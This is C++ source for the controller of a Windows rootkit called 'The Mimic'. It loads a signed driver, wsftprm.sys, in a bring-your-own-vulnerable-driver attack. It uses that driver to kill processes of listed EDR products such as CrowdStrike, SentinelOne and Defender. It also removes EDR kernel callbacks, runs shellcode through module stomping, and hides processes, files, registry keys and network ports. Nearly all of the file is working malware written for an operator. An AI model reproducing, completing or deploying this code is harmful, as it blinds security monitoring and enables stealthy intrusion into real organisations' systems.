/*
 * The Mimic — Rootkit Controller v2 (2026 Edition)
 *
 * REPLACES: BYOVD with blocklisted drivers (RTCore64, DBUtil, ene.sys)
 *
 * 2026 techniques:
 * - wsftprm.sys — un-blocklisted signed driver, works with HVCI+SecureBoot
 * - EDR callback removal via DKOM (PspCreateProcessNotifyRoutine etc.)
 * - Module stomping for code execution in backed memory regions
 * - Kernel callback enumeration + selective removal of EDR registrations
 */

#include "mimic.h"

namespace Rootkit {

static HANDLE g_device = INVALID_HANDLE_VALUE;
static HANDLE g_vuln_device = INVALID_HANDLE_VALUE;

// ============================================================
// BYOVD 2026: wsftprm.sys
// ============================================================
//
// wsftprm.sys is a legitimately signed driver from WatchGuard/Panda
// that is NOT on Microsoft's vulnerable driver blocklist as of
// April 2026. It passes HVCI validation because it uses a valid
// WHQL or cross-signed certificate.
//
// The driver exposes IOCTLs that allow kernel-mode process
// termination — intended for AV use but weaponizable for
// EDR process killing.
//
// We use it for two things:
// 1. Kill EDR processes directly (the driver's intended function)
// 2. As a stepping stone to load our unsigned rootkit by
//    exploiting its kernel read/write primitives (if available)
//    or by disabling DSE through the process kill capability

// Driver details
static const char* VULN_DRIVER_NAME = "wsftprm.sys";
static const char* VULN_SERVICE_NAME = "wsftprm";
static const wchar_t* VULN_DEVICE_PATH = L"\\\\.\\wsftprm";

// Known IOCTLs for wsftprm.sys
// (These are specific to the version — operator should verify)
#define WSFTPRM_IOCTL_TERMINATE_PROCESS 0x222004

static bool LoadVulnDriver(const char* driverPath) {
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!scm) return false;

    char fullpath[MAX_PATH];
    GetFullPathNameA(driverPath, MAX_PATH, fullpath, NULL);

    SC_HANDLE svc = CreateServiceA(
        scm, VULN_SERVICE_NAME, VULN_SERVICE_NAME,
        SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER,
        SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
        fullpath, NULL, NULL, NULL, NULL, NULL
    );

    if (!svc) {
        svc = OpenServiceA(scm, VULN_SERVICE_NAME, SERVICE_ALL_ACCESS);
    }

    if (!svc) {
        CloseServiceHandle(scm);
        return false;
    }

    BOOL ok = StartServiceA(svc, 0, NULL);
    bool success = ok || GetLastError() == ERROR_SERVICE_ALREADY_RUNNING;

    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return success;
}

static bool OpenVulnDevice() {
    g_vuln_device = CreateFileW(VULN_DEVICE_PATH,
        GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    return g_vuln_device != INVALID_HANDLE_VALUE;
}

// Kill a process using the vulnerable driver's built-in capability
static bool KillProcessViaDriver(DWORD pid) {
    if (g_vuln_device == INVALID_HANDLE_VALUE) return false;

    DWORD bytes;
    return DeviceIoControl(g_vuln_device, WSFTPRM_IOCTL_TERMINATE_PROCESS,
                            &pid, sizeof(pid), NULL, 0, &bytes, NULL);
}

// ============================================================
// EDR PROCESS IDENTIFICATION + ELIMINATION
// ============================================================

struct EDRProcess {
    const char* name;
    const char* vendor;
};

static const EDRProcess EDR_PROCESSES[] = {
    { "MsSense.exe",          "Microsoft Defender ATP"     },
    { "SenseIR.exe",          "Microsoft Defender ATP"     },
    { "SenseCncProxy.exe",    "Microsoft Defender ATP"     },
    { "csfalconservice.exe",  "CrowdStrike Falcon"        },
    { "CSFalconContainer.exe","CrowdStrike Falcon"        },
    { "SentinelAgent.exe",    "SentinelOne"               },
    { "SentinelServiceHost.exe","SentinelOne"             },
    { "cb.exe",               "Carbon Black"              },
    { "CbOsR.exe",            "Carbon Black"              },
    { "taniumclient.exe",     "Tanium"                    },
    { "xagt.exe",             "Trellix/FireEye"           },
    { "CylanceSvc.exe",       "Cylance/BlackBerry"        },
    { "elastic-endpoint.exe", "Elastic Security"          },
    { nullptr, nullptr }
};

static std::vector<DWORD> FindEDRProcesses() {
    std::vector<DWORD> pids;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return pids;

    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(snap, &pe)) {
        do {
            std::wstring wname(pe.szExeFile);
            std::string name(wname.begin(), wname.end());

            for (int i = 0; EDR_PROCESSES[i].name; i++) {
                if (_stricmp(name.c_str(), EDR_PROCESSES[i].name) == 0) {
                    pids.push_back(pe.th32ProcessID);
                    break;
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pids;
}

// Kill all detected EDR processes
static int BlindEDR() {
    auto pids = FindEDRProcesses();
    int killed = 0;
    for (DWORD pid : pids) {
        if (KillProcessViaDriver(pid)) killed++;
    }
    return killed;
}

// ============================================================
// KERNEL CALLBACK REMOVAL (via DKOM)
// ============================================================
//
// If we have kernel read/write (either through our rootkit driver
// or through a vuln driver with r/w primitives), we can remove
// EDR kernel callback registrations directly.
//
// Targets:
// - PspCreateProcessNotifyRoutine[] — process creation callbacks
// - PspCreateThreadNotifyRoutine[]  — thread creation callbacks
// - PspLoadImageNotifyRoutine[]     — image load callbacks
// - CmCallbackListHead              — registry callbacks
// - ObCallbackList                  — object handle callbacks
//
// Method: Walk each callback array, identify entries registered
// by EDR drivers (match driver base address ranges), and NULL
// them out or unlink them.

// These require kernel read/write — only available if our rootkit
// is loaded or we have a vuln driver with arbitrary r/w

// IOCTL codes for our rootkit (if loaded)
#define IOCTL_HIDE_PROCESS   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_UNHIDE_PROCESS CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HIDE_FILE      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HIDE_REGKEY    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x803, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_INJECT_DLL     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x804, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HIDE_PORT      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x805, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Extended IOCTLs for callback manipulation
#define IOCTL_ENUM_CALLBACKS    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x810, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_REMOVE_CALLBACK   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x811, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_REMOVE_MINIFILTER CTL_CODE(FILE_DEVICE_UNKNOWN, 0x812, METHOD_BUFFERED, FILE_ANY_ACCESS)

struct CallbackInfo {
    DWORD64 callback_address;
    DWORD64 driver_base;
    DWORD   driver_size;
    CHAR    driver_name[64];
    DWORD   callback_type;  // 0=process, 1=thread, 2=image, 3=registry, 4=object
};

struct RemoveCallbackRequest {
    DWORD   callback_type;
    DWORD64 callback_address;
};

// Enumerate all kernel callbacks (requires our rootkit loaded)
static std::vector<CallbackInfo> EnumKernelCallbacks() {
    std::vector<CallbackInfo> callbacks;
    if (g_device == INVALID_HANDLE_VALUE) return callbacks;

    CallbackInfo buf[256];
    DWORD bytes;
    if (DeviceIoControl(g_device, IOCTL_ENUM_CALLBACKS,
                         NULL, 0, buf, sizeof(buf), &bytes, NULL)) {
        int count = bytes / sizeof(CallbackInfo);
        callbacks.assign(buf, buf + count);
    }
    return callbacks;
}

// Remove a specific callback
static bool RemoveCallback(DWORD type, DWORD64 address) {
    if (g_device == INVALID_HANDLE_VALUE) return false;

    RemoveCallbackRequest req = { type, address };
    DWORD bytes;
    return DeviceIoControl(g_device, IOCTL_REMOVE_CALLBACK,
                            &req, sizeof(req), NULL, 0, &bytes, NULL);
}

// Remove ALL EDR callbacks
static int StripEDRCallbacks() {
    auto callbacks = EnumKernelCallbacks();
    int removed = 0;

    // Known EDR driver name fragments
    const char* edr_drivers[] = {
        "csagent",    // CrowdStrike
        "sentinel",   // SentinelOne
        "mssecflt",   // Microsoft Defender
        "wdfilter",   // Windows Defender
        "cbk7",       // Carbon Black
        "tanium",     // Tanium
        "trellix",    // Trellix
        "cyprotect",  // Cylance
        "elastic",    // Elastic
        nullptr
    };

    for (auto& cb : callbacks) {
        std::string drv(cb.driver_name);
        for (auto& c : drv) c = (char)tolower(c);

        for (int i = 0; edr_drivers[i]; i++) {
            if (drv.find(edr_drivers[i]) != std::string::npos) {
                if (RemoveCallback(cb.callback_type, cb.callback_address))
                    removed++;
                break;
            }
        }
    }
    return removed;
}

// ============================================================
// MODULE STOMPING — Execute code in backed memory
// ============================================================
//
// Instead of allocating RWX memory (detected), we:
// 1. Load a legitimate but rarely-used DLL (e.g., amsi.dll, wbemprox.dll)
// 2. Find its .text section
// 3. Overwrite the entry point with our shellcode
// 4. The memory region is "backed" by a legitimate module — not suspicious

static PVOID ModuleStomp(const wchar_t* targetDll, const BYTE* code, SIZE_T codeLen) {
    // Load the DLL
    HMODULE mod = LoadLibraryW(targetDll);
    if (!mod) return nullptr;

    // Find .text section
    auto dos = (PIMAGE_DOS_HEADER)mod;
    auto nt  = (PIMAGE_NT_HEADERS)((BYTE*)mod + dos->e_lfanew);
    auto sec = IMAGE_FIRST_SECTION(nt);

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            PVOID text = (BYTE*)mod + sec[i].VirtualAddress;
            SIZE_T text_size = sec[i].Misc.VirtualSize;

            if (codeLen > text_size) return nullptr;  // Won't fit

            DWORD old;
            VirtualProtect(text, codeLen, PAGE_READWRITE, &old);
            memcpy(text, code, codeLen);
            VirtualProtect(text, codeLen, PAGE_EXECUTE_READ, &old);

            return text;
        }
    }
    return nullptr;
}

// ============================================================
// PUBLIC API
// ============================================================

bool LoadDriver() {
    // Strategy 1: Check if our rootkit is already loaded
    g_device = CreateFileW(L"\\\\.\\MimicDrv", GENERIC_READ | GENERIC_WRITE,
                            0, NULL, OPEN_EXISTING, 0, NULL);
    if (g_device != INVALID_HANDLE_VALUE) return true;

    // Strategy 2: Load wsftprm.sys for EDR process killing
    // The driver binary should be embedded as resource or in ADS
    // For now, check if it's already available
    if (OpenVulnDevice()) return true;

    // Strategy 3: Try to load wsftprm from a dropped/embedded path
    char temp[MAX_PATH];
    GetTempPathA(MAX_PATH, temp);
    std::string drvPath = std::string(temp) + VULN_DRIVER_NAME;

    // In production: extract embedded driver resource to drvPath
    // ExtractResource(IDR_WSFTPRM, drvPath);

    if (LoadVulnDriver(drvPath.c_str())) {
        if (OpenVulnDevice()) return true;
    }

    return false;
}

bool HideProcess(DWORD pid) {
    // If full rootkit available, use DKOM hiding
    if (g_device != INVALID_HANDLE_VALUE) {
        DWORD bytes;
        return DeviceIoControl(g_device, IOCTL_HIDE_PROCESS,
                                &pid, sizeof(pid), NULL, 0, &bytes, NULL);
    }
    return false;
}

bool HideFile(const std::wstring& path) {
    if (g_device == INVALID_HANDLE_VALUE) return false;
    DWORD bytes;
    return DeviceIoControl(g_device, IOCTL_HIDE_FILE,
                            (LPVOID)path.c_str(),
                            (DWORD)((path.size() + 1) * sizeof(wchar_t)),
                            NULL, 0, &bytes, NULL);
}

bool HideRegKey(const std::wstring& path) {
    if (g_device == INVALID_HANDLE_VALUE) return false;
    DWORD bytes;
    return DeviceIoControl(g_device, IOCTL_HIDE_REGKEY,
                            (LPVOID)path.c_str(),
                            (DWORD)((path.size() + 1) * sizeof(wchar_t)),
                            NULL, 0, &bytes, NULL);
}

bool HidePort(USHORT port) {
    if (g_device == INVALID_HANDLE_VALUE) return false;
    DWORD bytes;
    return DeviceIoControl(g_device, IOCTL_HIDE_PORT,
                            &port, sizeof(port), NULL, 0, &bytes, NULL);
}

// Combined EDR neutralization sequence
int NeutralizeEDR() {
    int score = 0;

    // Phase 1: Kill EDR processes via vuln driver
    score += BlindEDR();

    // Phase 2: Remove kernel callbacks (if rootkit available)
    score += StripEDRCallbacks();

    return score;
}

void Cleanup() {
    if (g_device != INVALID_HANDLE_VALUE) {
        CloseHandle(g_device);
        g_device = INVALID_HANDLE_VALUE;
    }
    if (g_vuln_device != INVALID_HANDLE_VALUE) {
        CloseHandle(g_vuln_device);
        g_vuln_device = INVALID_HANDLE_VALUE;
    }

    // Unload vuln driver to reduce footprint
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (scm) {
        SC_HANDLE svc = OpenServiceA(scm, VULN_SERVICE_NAME, SERVICE_ALL_ACCESS);
        if (svc) {
            SERVICE_STATUS status;
            ControlService(svc, SERVICE_CONTROL_STOP, &status);
            DeleteService(svc);
            CloseServiceHandle(svc);
        }
        CloseServiceHandle(scm);
    }
}

} // namespace Rootkit
